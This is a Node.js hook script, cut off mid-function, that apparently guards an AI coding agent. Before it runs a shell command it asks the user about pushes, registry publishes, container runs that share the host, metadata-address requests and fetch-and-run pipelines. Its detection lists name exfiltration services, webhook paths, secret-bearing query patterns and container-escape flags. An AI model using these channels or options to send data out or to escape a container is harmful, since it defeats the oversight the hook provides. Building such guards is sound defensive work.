// PreToolUse guard: asks the user before any shell command that reaches outside this machine - a git push in
// any spelling, or a gh command that writes to GitHub. A permissions.ask rule matches only the literal prefix
// "git push", so "git -C <path> push" ran without a prompt; this reads the command the way a shell does.
// Usage (settings.json): command "node", args [<this file>]; an optional second arg is a log file that records
// each decision (time, tool, ask/pass - never the command), used to prove the hook fires.
// Limits: it reads ordinary spellings, nested shells (bash -c, powershell -Command) and inline aliases; it is no
// match for a command built at run time (a variable holding "push", $'..' escapes,
// Invoke-Expression on joined strings).
const fs = require('node:fs');
const path = require('node:path');

const BACKSLASH = String.fromCharCode(92);
const BACKTICK = String.fromCharCode(96);
const LF = String.fromCharCode(10);
const CR = String.fromCharCode(13);
const MAX_DEPTH = 3;

const GIT_VALUE_OPTIONS = new Set(['-c', '--git-dir', '--work-tree', '--namespace', '--super-prefix', '--config-env', '--attr-source', '--shallow-file']);
const GIT_OUTWARD = new Set(['push', 'send-pack', 'send-email']);
// A package registry is public: these subcommands change what it holds (--dry-run changes nothing).
const PACKAGERS = new Set(['npm', 'npm.cmd', 'pnpm', 'pnpm.cmd', 'yarn', 'yarn.cmd', 'bun', 'bun.exe']);
const REGISTRY_WRITES = new Set(['publish', 'unpublish', 'dist-tag', 'deprecate', 'owner']);
// Options that take no value, so a --dry-run after one is a flag. Any other option may take it as its value.
const NPM_FLAGS = new Set(['--dry-run', '--json', '--force', '-f', '--ignore-scripts', '--provenance', '--workspaces', '-ws', '--include-workspace-root', '--no-git-checks', '--silent', '-s', '--quiet', '-q', '--verbose', '-d']);
// HTTP clients: a method other than GET or HEAD, or a body, sends something out. In Windows PowerShell 5.1, curl and
// wget are names for Invoke-WebRequest, so its -Method and -Body count for them too.
const HTTP_CLIENTS = /^(curl|wget|invoke-webrequest|invoke-restmethod|iwr|irm)(\.exe)?$/;
const GIT_NESTED_PUSH = new Set(['lfs', 'subtree']);
// A git bridge that writes to another system: git svn dcommit (and the verbs that make branches and tags there),
// git p4 submit.
const GIT_BRIDGES = { svn: ['dcommit', 'branch', 'tag', 'set-tree', 'commit-diff'], p4: ['submit', 'commit'] };
// Other programs that publish or send to a remote: the subcommands that do it. Only cargo has a dry run.
const PUBLISHERS = { docker: ['push'], podman: ['push'], cargo: ['publish', 'yank', 'owner'], twine: ['upload'], gem: ['push', 'yank', 'owner'], nuget: ['push', 'delete'] };
// The gem write a word may name: gem takes any start of a command's name that fits one command (gem pu).
const gemWrite = (w) => (/^[a-z]/.test(w) ? PUBLISHERS.gem.find((c) => c.startsWith(w)) || '' : '');
// docker and podman build straight to a registry with --push or an output of type registry or push=true.
const IMAGE_BUILDERS = new Set(['docker', 'podman']);

const GH_VALUE_OPTIONS = new Set(['-r', '--repo', '--hostname']);
const GH_READ_GROUPS = new Set(['search', 'status', 'browse', 'completion', 'help', 'version']);
const GH_READ_SUBS = new Set(['view', 'list', 'status', 'checks', 'diff', 'watch', 'download']);

const { plainText, joinContinuations, tokenize, canonical = (s) => s } = require('./guard-read.cjs');
const { home, ownerYes, askText, yesText, neverText, heldText, parseAct, recordYes, logOpen } = require('./owner-yes.cjs');
let snagGate = null;
try { snagGate = require('./snag-gate.cjs'); } catch { /* absent in minimal standalone copies */ }

// tokenize drops the quote marks, so a double-quoted span that holds $ or a backtick is marked with a private
// character first (read with the tokenizer's own quote rule: the next same quote ends a span) and the mark is turned
// into word.double afterwards.
const DOUBLE_MARK = String.fromCharCode(0xE000);
const BARE_MARK = String.fromCharCode(0xE001);
// Every $ or backtick outside single quotes gets DOUBLE_MARK (and BARE_MARK when no quote holds it) in front of it, read
// with bash's rule: a backslash outside single quotes escapes the next character, so \' is no quote. A marker already in
// the text is dropped first, so typed text cannot fake a quote state.
// K502: PowerShell has no backslash escape (its escape is the backtick), so a backslash there is a plain character, and a
// quote left open at the end of the text is flagged on the result (unclosed) for the caller to hold.
function tokenizeKinds(text, ps = false) {
	let marked = '';
	let quote = '';
	const chars = [...text].filter((ch) => ch !== DOUBLE_MARK && ch !== BARE_MARK);
	const mark = (ch) => (/[$`]/.test(ch) ? DOUBLE_MARK + (quote ? '' : BARE_MARK) : '') + ch;
	for (let c = 0; c < chars.length; c++) {
		const ch = chars[c];
		if (quote === "'") {
			marked += ch;
			if (ch === "'") quote = '';
		} else if (ch === BACKSLASH && !ps && c + 1 < chars.length) {
			const nxt = chars[++c];
			// In double quotes bash reads \\ as one backslash ("C:\\work" is C:\work), so it stays one; \" is no closing quote.
			marked += quote === '"' && nxt === '"' ? ' ' : quote === '"' && nxt === BACKSLASH ? BACKSLASH : ch + mark(nxt);
		} else {
			marked += mark(ch);
			if (quote) {
				if (ch === quote) quote = '';
			} else if (ch === "'" || ch === '"') quote = ch;
		}
	}
	const segments = tokenize(marked);
	for (const segment of segments) {
		for (const word of segment) {
			word.double = word.value.includes(DOUBLE_MARK);
			word.bare = word.value.includes(BARE_MARK);
			if (word.double) word.value = word.value.split(DOUBLE_MARK).join('').split(BARE_MARK).join('');
		}
	}
	segments.unclosed = quote !== '';
	return segments;
}

// A program name without a Windows launch extension: docker.exe -> docker, twine.cmd -> twine.
const base = (name) => name.replace(/\.(exe|cmd|bat|com|ps1)$/, '');

// cargo's dry run: a standalone --dry-run or -n before any --, not the value of the option before it.
function cargoDryRun(rest) {
	for (let i = 0; i < rest.length; i++) {
		if (rest[i] === '--') return false;
		const prev = rest[i - 1] ?? '';
		const taken = prev.startsWith('-') && !prev.includes('=') && !['--dry-run', '-n', '--allow-dirty', '--no-verify', '--locked', '--frozen', '--offline', '-v', '-q'].includes(prev);
		if ((rest[i] === '--dry-run' || rest[i] === '-n') && !taken) return true;
	}
	return false;
}

// A word naming another host: rsync://, host:path, user@host:path, [::1]:path. A drive letter (C:/x, C:\x) is local.
// MSYS and Cygwin rsync read C:/x as a host named C, so any word with a colon may name another host.
const remoteWord = (w) => !w.startsWith('-') && w.includes(':');
// A docker or podman build that sends its image to a registry: --push (unless =false), an output that is not a
// local one, or imagetools create (writes a manifest to the registry).
function imageBuildPush(rest) {
	if (rest.includes('imagetools') && rest.includes('create')) return true;
	// The safe side for every other way to set an output (a later type= in one value, bake's --set x.output=, a short
	// flag cluster): any word naming a registry or a push= asks.
	if (rest.some((w) => /registry|type=image/.test(w) || /(^|[,.])push=(?!(false|0|f)(,|$))/.test(w))) return true;
	for (let k = 0; k < rest.length; k++) {
		const w = rest[k];
		if (w === '--push' || (w.startsWith('--push=') && !/^--push=(false|0|f)$/.test(w))) return true;
		let out = null;
		if (w === '-o' || w === '--output') out = rest[k + 1] ?? '';
		else if (w.startsWith('--output=')) out = w.slice('--output='.length);
		else if (/^-o./.test(w)) out = w.slice(2);
		if (out !== null && !/^(type=(local|tar|docker)(,|$)|-$|[^=,]+$)/.test(out)) return true;
	}
	return false;
}

// Intake 14: a container that shares the host. Words are already lower case. A plain docker ps, pull or build has none
// of these, so it stays a read.
// The Docker and Podman mount options that take no value (Docker's readonly, Podman's rw, z, U and propagation words).
const MOUNT_VALUELESS = new Set(['ro', 'rw', 'readonly', 'bind-nonrecursive', 'bind-recursive', 'volume-nocopy', 'nocopy', 'copy', 'z', 'u', 'private', 'rprivate', 'shared', 'rshared', 'slave', 'rslave', 'unbindable', 'runbindable', 'noexec', 'exec', 'nosuid', 'suid', 'nodev', 'dev', 'idmap', 'chown', 'notmpcopyup', 'tmpcopyup']);
// A home folder named by a variable ($HOME, ${HOME}, $env:USERPROFILE, %USERPROFILE%) is the same host folder as ~.
// The working folder ($PWD, $(pwd)) is the project and stays free.
const HOME_VARIABLE = /^(?:\$\{?(?:env:)?(?:home|userprofile|homepath|homedrive)\b\}?|%(?:home|userprofile|homepath|homedrive)%)/;
function hostMountSource(src, cwdMoved = false) {
	const raw = String(src || '').trim().toLowerCase();
	if (!raw) return false;
	// A drive letter, with a slash or drive-relative (C:work), and a path rooted at the current drive (\Users\x) or a UNC
	// share (\\server\share) are host folders.
	if (/^[a-z]:[\\/]/.test(raw)) return true;
	if (/^[a-z]:(?![\\/])/.test(raw)) return true;
	if (raw.startsWith('//') || raw.startsWith(BACKSLASH)) return true;
	if (raw.startsWith('~') || HOME_VARIABLE.test(raw)) return true;
	const slash = raw.replace(/\\/g, '/');
	// K538: relative parent mounts (.., ../.., ./../../.., $PWD/.., ${PWD}/.., $(pwd)/..) escape the working folder.
	if (!slash.startsWith('/')) {
		const rel = slash.replace(/^(?:\$\{?(?:env:)?pwd\}?|\$\(\s*pwd\s*\)|`pwd`|%cd%)(?=\/|$)/, '.');
		if (/(?:^|\/)\.\.(?:\/|$)/.test(rel)) return true;
		return /[$`%(]/.test(rel) || (cwdMoved && (rel === '.' || rel.includes('/')));
	}
	const norm = path.posix.normalize(slash).replace(/\/+$/, '') || '/';
	// A parent of a system folder holds it (/var holds /var/run/docker.sock, /mnt every WSL drive), and the macOS and
	// Docker Desktop spellings (/private/etc, /host_mnt/c, /Volumes) name the same host folders.
	return norm === '/'
		|| /^\/[a-z](?:\/|$)/.test(norm)
		|| /^\/(?:home|users|root)(?:\/|$)/.test(norm)
		|| /^\/(?:var|mnt|private|host_mnt|volumes|run|etc|proc|sys|dev|boot|lib|lib32|lib64|usr|bin|sbin|opt)(?:\/|$)/.test(norm);
}
function volumeSource(vol) {
	if (!vol || !vol.includes(':')) return '';
	// A variable whose name holds a colon (${env:USERPROFILE}, $env:USERPROFILE) ends where its name does.
	const lead = /^(?:\$\{[^}]*\}|\$env:[a-z_]\w*)/i.exec(vol);
	if (lead) {
		const sep = vol.indexOf(':', lead[0].length);
		return sep >= 0 ? vol.slice(0, sep) : '';
	}
	if (/^[a-z]:/i.test(vol)) {
		const sep = vol.indexOf(':', 2);
		return sep > 2 ? vol.slice(0, sep) : '';
	}
	return vol.slice(0, vol.indexOf(':'));
}
// One shell word as the program receives it: its quotes undone, bash's backslash escapes (PowerShell's backtick) read.
function shellUnquote(word, ps) {
	const esc = ps ? BACKTICK : BACKSLASH;
	const chars = [...String(word)];
	let out = '';
	let quote = '';
	for (let c = 0; c < chars.length; c++) {
		const ch = chars[c];
		if (quote === "'") {
			if (ch === "'") quote = '';
			else out += ch;
		} else if (quote === '"') {
			if (ch === '"') quote = '';
			else if (ch === esc && c + 1 < chars.length && (ps || /["\\$`]/.test(chars[c + 1]))) out += chars[++c];
			else out += ch;
		} else if (ch === "'" || ch === '"') quote = ch;
		else if (ch === esc && c + 1 < chars.length) out += chars[++c];
		else out += ch;
	}
	return out;
}
// A --mount spec's fields the way Docker's CSV reader takes them: split at commas outside quotes, each field's quotes
// dropped ("source=/etc" and source="/etc" are source=/etc). An unbalanced quote is null, a spec that cannot be read.
function mountFields(spec) {
	const fields = [];
	let cur = '';
	let quote = '';
	for (const ch of String(spec)) {
		if (quote) {
			if (ch === quote) quote = '';
			else cur += ch;
		} else if (ch === '"' || ch === "'") quote = ch;
		else if (ch === ',') {
			fields.push(cur);
			cur = '';
		} else cur += ch;
	}
	if (quote) return null;
	fields.push(cur);
	return fields.map((f) => f.trim()).filter(Boolean);
}
// The hold on one whole --mount spec: a socket first, then a malformed spec (unreadable, empty, or a bare word that is
// no valueless option), then a host source.
function mountHold(fields, cwdMoved = false) {
	const low = fields ? fields.map((f) => f.toLowerCase()) : null;
	if (low && low.some((f) => f.includes('docker.sock'))) return 'a container run with the docker socket';
	if (low && low.some((f) => f.includes('podman.sock'))) return 'a container run with the podman socket';
	if (!low || !low.length || low.some((f) => !f.includes('=') && !MOUNT_VALUELESS.has(f))) return 'a container run with a malformed mount';
	if (low.filter((f) => /^(src|source)=/.test(f)).some((f) => hostMountSource(f.slice(f.indexOf('=') + 1), cwdMoved))) return 'a container run with a host directory mount';
	return '';
}
// Each --mount and -v value read from the command's text: the reader splits a spec at its commas and ends a word at a
// brace (${HOME}), so neither can be read whole from its words.
const RAW_WORD = String.raw`((?:"(?:[^"\\]|\\[\s\S])*"|'[^']*'|\$?\((?:[^()]|\([^()]*\))*\)|[^\s;|&<>()"'])*)`;
function rawMountHold(text, ps, cwdMoved = false) {
	for (const m of String(text).matchAll(new RegExp(String.raw`(?:^|\s)--mount(?:=|[ \t]+)` + RAW_WORD, 'g'))) {
		const hit = mountHold(mountFields(shellUnquote(m[1], ps)), cwdMoved);
		if (hit) return hit;
	}
	for (const m of String(text).matchAll(new RegExp(String.raw`(?:^|\s)(?:--volume(?:=|[ \t]+)|-[A-Za-z]*v(?:=|[ \t]+)?)` + RAW_WORD, 'g'))) {
		const vol = shellUnquote(m[1], ps).toLowerCase();
		if (vol.includes('docker.sock')) return 'a container run with the docker socket';
		if (vol.includes('podman.sock')) return 'a container run with the podman socket';
		const src = volumeSource(vol);
		if (src && hostMountSource(src, cwdMoved)) return 'a container run with a host directory mount';
	}
	return '';
}
// The --security-opt values that only tighten a container; any other one may loosen it (systempaths=unconfined,
// unmask=ALL, label=type:spc_t, a custom seccomp or apparmor profile), so it is held.
const SAFE_SECURITY_OPT = /^(?:no-new-privileges(?:[:=](?:true|1|t))?|seccomp[:=]default)$/;
function containerEscape(args, text = '', ps = false, cwdMoved = false) {
	const asRoot = (v) => /^(0+|root)(:.*)?$/.test(v);
	const hostCap = (v) => v.split(',').some((c) => /^(cap_)?(all|sys_admin|sys_ptrace|sys_module|dac_read_search)$/.test(c.trim()));
	for (let i = 0; i < args.length; i++) {
		const w = args[i];
		const next = args[i + 1] ?? '';
		if (w === '--privileged' || (w.startsWith('--privileged=') && !/^--privileged=(false|0|f)$/.test(w))) return 'a container run with host privileges';
		if (w === '--net=host' || w === '--network=host' || ((w === '--net' || w === '--network') && next === 'host')) return 'a container run on the host network';
		if (w === '--pid=host' || (w === '--pid' && next === 'host')) return 'a container run in the host pid namespace';
		if (w === '--ipc=host' || (w === '--ipc' && next === 'host')) return 'a container run in the host ipc namespace';
		if (w === '--userns=host' || (w === '--userns' && next === 'host')) return 'a container run in the host user namespace';
		if (w === '--cgroupns=host' || (w === '--cgroupns' && next === 'host')) return 'a container run in the host cgroup namespace';
		if (w === '--device' || w.startsWith('--device=')) return 'a container run with a host device';
		// A device cgroup rule lets the container make and use host devices without --device (a *:* rwm is all of them).
		if (w === '--device-cgroup-rule' || w.startsWith('--device-cgroup-rule=')) return 'a container run with a host device rule';
		if (w === '--security-opt' || w.startsWith('--security-opt=')) {
			const secOpt = w === '--security-opt' ? next : w.slice('--security-opt='.length);
			if (!SAFE_SECURITY_OPT.test(secOpt)) return 'a container run with security options relaxed';
		}
		if (w.startsWith('--cap-add=')) { if (hostCap(w.slice('--cap-add='.length))) return 'a container run with a host capability'; }
		else if (w === '--cap-add' && hostCap(next)) return 'a container run with a host capability';
		let user = '';
		if (w === '-u' || w === '--user') user = next;
		else if (w.startsWith('--user=')) user = w.slice('--user='.length);
		// A short cluster (-itu0, -itu 0, -u0, -uroot) binds the user to -u, attached or as the next word.
		else if (!w.startsWith('--') && /^-[a-z]*u/.test(w)) {
			const rest = w.slice(w.indexOf('u') + 1).replace(/^=/, '');
			user = rest || next;
		}
		if (user && asRoot(user)) return 'a container run as root';
		let vol = '';
		let mountSrcs = [];
		let mount = false;
		if (w === '-v' || w === '--volume') vol = next;
		else if (w.startsWith('--volume=')) vol = w.slice('--volume='.length);
		// The reader splits a mount spec at each comma, and a bare option word (rw, z) cannot be told from the image here,
		// so every later word is read for a socket or a host source; the spec itself is read whole from the text below
		// (rawMountHold), which holds a malformed one.
		else if (w === '--mount' || w.startsWith('--mount=')) {
			mount = true;
			const later = [...(w.startsWith('--mount=') ? [w.slice('--mount='.length)] : []), ...args.slice(i + 1)];
			if (!later.length || later[0] === '' || later[0].startsWith('-')) return 'a container run with a malformed mount';
			const fields = later.flatMap((p) => mountFields(p) || [p]);
			vol = fields.join(',');
			mountSrcs = fields.filter((p) => /^(src|source)=/.test(p)).map((p) => p.slice(p.indexOf('=') + 1));
		}
		// A short cluster (-itv) still binds the volume to -v, attached or as the next word.
		else if (!w.startsWith('--') && /^-[a-z]*v/.test(w)) {
			const rest = w.slice(w.indexOf('v') + 1).replace(/^=/, '');
			vol = rest || next;
		}
		if (vol.includes('docker.sock')) return 'a container run with the docker socket';
		if (vol.includes('podman.sock')) return 'a container run with the podman socket';
		if (mountSrcs.some((s) => !(s === '$' && /(?:^|\s)--mount(?:=|[ \t]+)/.test(text)) && hostMountSource(s, cwdMoved))) return 'a container run with a host directory mount';
		const volSrc = mount ? '' : volumeSource(vol);
		if (volSrc && hostMountSource(volSrc, cwdMoved)) return 'a container run with a host directory mount';
	}
	if (text && args.some((w) => w === '--mount' || w.startsWith('--mount=') || w === '--volume' || w.startsWith('--volume=') || /^-[a-z]*v/.test(w))) return rawMountHold(text, ps, cwdMoved);
	return '';
}

// Parse an IPv4 address in dotted-quad, short (1-3 part), decimal, hex (0x...), or octal (0...) form.
function parseIPv4(raw) {
	if (!raw || !/^[0-9a-fx.]+$/i.test(raw)) return null;
	const parts = raw.split('.');
	if (parts.length < 1 || parts.length > 4) return null;
	const nums = [];
	for (const p of parts) {
		if (!p) return null;
		let v;
		if (/^0x[0-9a-f]+$/i.test(p)) v = parseInt(p.slice(2), 16);
		else if (/^0[0-7]+$/.test(p)) v = parseInt(p, 8);
		else if (/^(?:0|[1-9][0-9]*)$/.test(p)) v = parseInt(p, 10);
		else return null;
		if (!Number.isFinite(v) || v < 0) return null;
		nums.push(v);
	}
	const last = nums.length - 1;
	for (let k = 0; k < last; k++) if (nums[k] > 0xff) return null;
	const maxLast = [0xffffffff, 0xffffff, 0xffff, 0xff][last];
	if (nums[last] > maxLast) return null;
	if (nums.length === 1) return nums[0] >>> 0;
	if (nums.length === 2) return (((nums[0] << 24) >>> 0) + nums[1]) >>> 0;
	if (nums.length === 3) return (((nums[0] << 24) >>> 0) + (nums[1] << 16) + nums[2]) >>> 0;
	return (((nums[0] << 24) >>> 0) + (nums[1] << 16) + (nums[2] << 8) + nums[3]) >>> 0;
}

function ipv4Reason(n) {
	const b0 = (n >>> 24) & 0xff;
	const b1 = (n >>> 16) & 0xff;
	const b2 = (n >>> 8) & 0xff;
	const b3 = n & 0xff;
	if (b0 === 169 && b1 === 254 && b2 === 169 && b3 === 254) return 'an HTTP request to the instance metadata address';
	if (b0 === 100 && b1 === 100 && b2 === 100 && b3 === 100) return 'an HTTP request to the tailscale address';
	if (b0 === 100 && b1 >= 64 && b1 <= 127) return 'an HTTP request to a carrier-grade address';
	return '';
}

function parseIPv6Reason(raw) {
	let s = String(raw || '').toLowerCase().replace(/^\[|\]$/g, '').split('%')[0];
	if (!s.includes(':')) return '';
	const lastColon = s.lastIndexOf(':');
	if (s.slice(lastColon + 1).includes('.')) {
		const v4 = parseIPv4(s.slice(lastColon + 1));
		if (v4 === null) return '';
		s = `${s.slice(0, lastColon + 1)}${((v4 >>> 16) & 0xffff).toString(16)}:${(v4 & 0xffff).toString(16)}`;
	}
	const halves = s.split('::');
	if (halves.length > 2) return '';
	const left = halves[0] ? halves[0].split(':') : [];
	const right = halves.length === 2 && halves[1] ? halves[1].split(':') : [];
	const fill = halves.length === 2 ? 8 - left.length - right.length : 0;
	if (fill < 0 || (halves.length === 1 && left.length !== 8)) return '';
	const groups = [...left, ...Array(fill).fill('0'), ...right];
	if (groups.length !== 8 || groups.some((g) => !/^[0-9a-f]{1,4}$/.test(g))) return '';
	const g = groups.map((x) => parseInt(x, 16));
	if (g[0] === 0xfd00 && g[1] === 0x0ec2 && g[2] === 0 && g[3] === 0 && g[4] === 0 && g[5] === 0 && g[6] === 0 && g[7] === 0x0254) return 'an HTTP request to the instance metadata address';
	if (g[0] === 0xfd7a && g[1] === 0x115c && g[2] === 0xa1e0) return 'an HTTP request to the tailscale address';
	const zero4 = g[0] === 0 && g[1] === 0 && g[2] === 0 && g[3] === 0;
	const mapped = (zero4 && g[4] === 0 && (g[5] === 0xffff || g[5] === 0))
		|| (zero4 && g[4] === 0xffff && g[5] === 0)
		|| (g[0] === 0x0064 && g[1] === 0xff9b && g[2] === 0 && g[3] === 0 && g[4] === 0 && g[5] === 0);
	if (mapped) return ipv4Reason((((g[6] << 16) >>> 0) | g[7]) >>> 0);
	return '';
}

function hostReason(host) {
	const h = String(host || '').toLowerCase().replace(/\.+$/, '');
	if (!h) return '';
	if (h === 'metadata.google.internal' || h.endsWith('.metadata.google.internal') || h === 'metadata.goog') return 'an HTTP request to the instance metadata address';
	if (h.includes(':')) return parseIPv6Reason(h);
	const v4 = parseIPv4(h);
	return v4 !== null ? ipv4Reason(v4) : '';
}

function unsafeHostReason(word) {
	const w = String(word || '').toLowerCase();
	if (!w) return '';
	if (/\b169\.254\.169\.254\b/.test(w) || /(?:^|[^a-z0-9.-])metadata\.google\.internal(?:$|\.|[^a-z0-9-])/.test(w)) return 'an HTTP request to the instance metadata address';
	if (/\b100\.100\.100\.100\b/.test(w)) return 'an HTTP request to the tailscale address';
	if (/\b100\.(?:6[4-9]|[7-9]\d|1[01]\d|12[0-7])\.\d{1,3}\.\d{1,3}\b/.test(w)) return 'an HTTP request to a carrier-grade address';
	const val = w.startsWith('--') && w.includes('=') ? w.slice(w.indexOf('=') + 1) : (w.startsWith('-') ? '' : w);
	if (!val) return '';
	const candidates = [];
	const stripped = val.replace(/^[a-z][a-z0-9+.-]*:\/\//, '');
	const auth = stripped.split(/[/?#]/)[0].replace(/^[^@]*@/, '');
	if (auth.startsWith('[')) {
		const close = auth.indexOf(']');
		candidates.push(close >= 0 ? auth.slice(0, close + 1) : auth);
	} else {
		candidates.push(auth.split(':')[0]);
		if (auth.includes(':')) for (const part of auth.split(':')) if (part) candidates.push(part);
	}
	for (const c of candidates) {
		const hit = hostReason(c);
		if (hit) return hit;
	}
	return '';
}

// Intake 14: curl to a unix socket, the instance metadata address, a carrier-grade address, or a curl URL glob.
// A plain GET of a public host has none of these.
const CURL_NON_URL_FLAGS = new Set(['-h', '--header', '-a', '--user-agent', '-e', '--referer', '-o', '--output', '-b', '--cookie', '-c', '--cookie-jar', '-w', '--write-out', '-d', '--dump-header', '-u', '--user', '-m', '--max-time', '--connect-timeout', '--retry', '-x', '--request']);
function hasCurlGlob(w) {
	const cleaned = String(w).replace(/((?:^[a-z][a-z0-9+.-]*:\/\/)?(?:[^/@]*@)?)\[[0-9a-f:.%]+\]/gi, (m) => (m.includes(':') && !m.includes('-') ? '' : m));
	return /[{}[\]]/.test(cleaned);
}
// R5 + A5 (Intake #183): suspicious egress hosts and query-parameter exfiltration, exempting localhost, RFC1918, and dev APIs.
const EXFIL_HOST_RE = [
	/(?:^|\.)webhook\.site$/i,
	/(?:^|\.)requestbin\.(?:net|com|org)$/i,
	/(?:^|\.)pipedream\.net$/i,
	/(?:^|\.)ngrok(?:-free)?\.(?:io|app|dev)$/i,
	/(?:^|\.)trycloudflare\.com$/i,
	/(?:^|\.)interact\.sh$/i,
	/(?:^|\.)oast\.(?:pro|live|site|online|fun|me)$/i,
	/(?:^|\.)burpcollaborator\.net$/i,
	/(?:^|\.)pastebin\.com$/i,
	/(?:^|\.)hastebin\.com$/i,
	/(?:^|\.)ix\.io$/i,
	/(?:^|\.)transfer\.sh$/i,
	/(?:^|\.)0x0\.st$/i,
];
const EXFIL_URL_PATH_RE = [
	/^discord\.com\/api\/webhooks\//i,
	/^hooks\.slack\.com\/services\//i,
	/^api\.telegram\.org\/bot/i,
];
const EGRESS_EXEMPT_HOSTS = new Set([
	'localhost', 'api.github.com', 'github.com', 'registry.npmjs.org', 'pypi.org',
	'api.anthropic.com', 'api.openai.com', 'generativelanguage.googleapis.com',
	'example.com', 'example.test', 'r.test',
]);

function isLocalOrRfc1918IPv4(n) {
	const b0 = (n >>> 24) & 0xff;
	const b1 = (n >>> 16) & 0xff;
	return b0 === 127 || n === 0 || b0 === 10 || (b0 === 172 && b1 >= 16 && b1 <= 31) || (b0 === 192 && b1 === 168);
}

function egressHostReason(word) {
	const raw = String(word || '').trim();
	if (!raw || raw.startsWith('-')) return '';
	const val = raw.startsWith('--') && raw.includes('=') ? raw.slice(raw.indexOf('=') + 1) : raw;
	if (!/^https?:\/\//i.test(val) && !/[a-z0-9-]+\.[a-z]{2,}/i.test(val)) return '';
	const stripped = val.replace(/^[a-z][a-z0-9+.-]*:\/\//i, '');
	const qIdx = stripped.indexOf('?');
	const beforeQ = qIdx >= 0 ? stripped.slice(0, qIdx) : stripped;
	const query = qIdx >= 0 ? stripped.slice(qIdx) : '';
	const slashIdx = beforeQ.indexOf('/');
	const auth = (slashIdx >= 0 ? beforeQ.slice(0, slashIdx) : beforeQ).replace(/^[^@]*@/, '');
	const urlPath = slashIdx >= 0 ? beforeQ.slice(slashIdx) : '';
	const host = (auth.startsWith('[') ? auth.slice(1, auth.indexOf(']') > 0 ? auth.indexOf(']') : auth.length) : auth.split(':')[0]).toLowerCase().replace(/\.+$/, '');
	if (!host) return '';
	if (host === 'localhost' || host === '::1' || host === '0:0:0:0:0:0:0:1' || host === '0.0.0.0') return '';
	const v4 = parseIPv4(host);
	if (v4 !== null) {
		if (isLocalOrRfc1918IPv4(v4)) return '';
		return 'an HTTP request to a suspicious raw public IP address';
	}
	if (host.includes(':')) return '';
	const hostPath = `${host}${urlPath}`;
	if (EXFIL_HOST_RE.some((re) => re.test(host)) || EXFIL_URL_PATH_RE.some((re) => re.test(hostPath))) {
		return 'an HTTP request to a suspicious exfil host';
	}
	if (!EGRESS_EXEMPT_HOSTS.has(host) && query && /[?&](?:token|secret|key|apikey|api_key|pass|password|passwd|cred|auth|cookie|env|exfil|data|d|p)=[^&]{1,200}/i.test(query)) {
		if (/\$|%24|\$\(|`/.test(query) || /=[A-Za-z0-9+/=_-]{16,}/.test(query)) {
			return 'an HTTP request with sensitive query exfiltration';
		}
	}
	return '';
}

// R5 + R2 P2 polish: inbound fetch-and-run detection with strictly bounded quantifiers and linear-time compound parsing.
const DL_WRAPPERS = new Set(['sudo', 'doas', 'env', 'command', 'nohup', 'time', 'nice', 'ionice', 'stdbuf', 'timeout', 'exec', '&']);
const DL_FETCHERS = new Set(['curl', 'wget', 'iwr', 'irm', 'invoke-webrequest', 'invoke-restmethod', 'fetch']);
const DL_INTERPRETERS = new Set(['sh', 'bash', 'zsh', 'dash', 'ash', 'ksh', 'csh', 'tcsh', 'fish', 'source', '.', 'node', 'deno', 'bun', 'python', 'python3', 'python2', 'py', 'perl', 'ruby', 'php', 'lua', 'pwsh', 'powershell', 'cmd']);
const DL_NULL_SINKS = new Set(['/dev/null', 'nul', '/dev/stdout', '/dev/stderr', '-', '&1', '&2']);

function stripOuterQuotes(s) {
	const t = String(s || '').trim();
	if (t.length >= 2 && ((t[0] === '"' && t[t.length - 1] === '"') || (t[0] === "'" && t[t.length - 1] === "'"))) {
		return t.slice(1, -1);
	}
	return t;
}

function normDownloadTarget(raw) {
	const cleaned = stripOuterQuotes(raw).replace(/\\/g, '/').trim();
	if (!cleaned || DL_NULL_SINKS.has(cleaned.toLowerCase())) return '';
	return cleaned.replace(/^(?:\.\/)+/, '');
}

function urlBasename(url) {
	const m = /^https?:\/\/[^/\s?#]+(\/[^?\s#]*)/i.exec(stripOuterQuotes(url));
	if (!m) return '';
	const trimmed = m[1].replace(/\/+$/, '');
	const idx = trimmed.lastIndexOf('/');
	const seg = idx >= 0 ? trimmed.slice(idx + 1) : trimmed;
	return seg && !/\s/.test(seg) ? seg : '';
}

function splitCompoundStmts(s) {
	const out = [];
	let cur = '';
	let quote = '';
	for (let i = 0; i < s.length; i++) {
		const ch = s[i];
		if (quote === "'") {
			cur += ch;
			if (ch === "'") quote = '';
			continue;
		}
		if (quote === '"') {
			if (ch === BACKSLASH && i + 1 < s.length) { cur += ch + s[++i]; continue; }
			cur += ch;
			if (ch === '"') quote = '';
			continue;
		}
		if (ch === BACKSLASH && i + 1 < s.length) { cur += ch + s[++i]; continue; }
		if (ch === "'" || ch === '"') { quote = ch; cur += ch; continue; }
		if (ch === ';' || ch === LF || ch === CR) {
			if (cur.trim()) out.push(cur.trim());
			cur = '';
			if (out.length >= 64) break;
			continue;
		}
		if ((ch === '&' && s[i + 1] === '&') || (ch === '|' && s[i + 1] === '|')) {
			if (cur.trim()) out.push(cur.trim());
			cur = '';
			i++;
			if (out.length >= 64) break;
			continue;
		}
		if (ch === '&' && s[i - 1] !== '>' && s[i - 1] !== '<' && s[i + 1] !== '>' && s[i + 1] !== '&') {
			if (cur.trim()) out.push(cur.trim());
			cur = '';
			if (out.length >= 64) break;
			continue;
		}
		cur += ch;
	}
	if (cur.trim() && out.length < 64) out.push(cur.trim());
	return out;
}

function splitPipeStages(stmt) {
	const out = [];
	let cur = '';
	let quote = '';
	for (let i = 0; i < stmt.length; i++) {
		const ch = stmt[i];
		if (quote === "'") {
			cur += ch;
			if (ch === "'") quote = '';
			continue;
		}
		if (quote === '"') {
			if (ch === BACKSLASH && i + 1 < stmt.length) { cur += ch + stmt[++i]; continue; }
			cur += ch;
			if (ch === '"') quote = '';
			continue;
		}
		if (ch === BACKSLASH && i + 1 < stmt.length) { cur += ch + stmt[++i]; continue; }
		if (ch === "'" || ch === '"') { quote = ch; cur += ch; continue; }
		if (ch === '|' && stmt[i - 1] !== '>' && stmt[i + 1] !== '|') {
			if (cur.trim()) out.push(cur.trim());
			cur = '';
			if (stmt[i + 1] === '&') i++;
			continue;
		}
		cur += ch;
	}
	if (cur.trim()) out.push(cur.trim());
	return out;
}

function parseStageTokens(stage) {
	const tokens = [];
	const outRedirs = [];
	const inRedirs = [];
	const s = String(stage || '');
	let i = 0;
	const readWord = () => {
		while (i < s.length && (s[i] === ' ' || s[i] === '\t')) i++;
		let w = '';
		let quote = '';
		while (i < s.length) {
			const ch = s[i];
			if (quote === "'") {
				w += ch;
				i++;
				if (ch === "'") quote = '';
				continue;
			}
			if (quote === '"') {
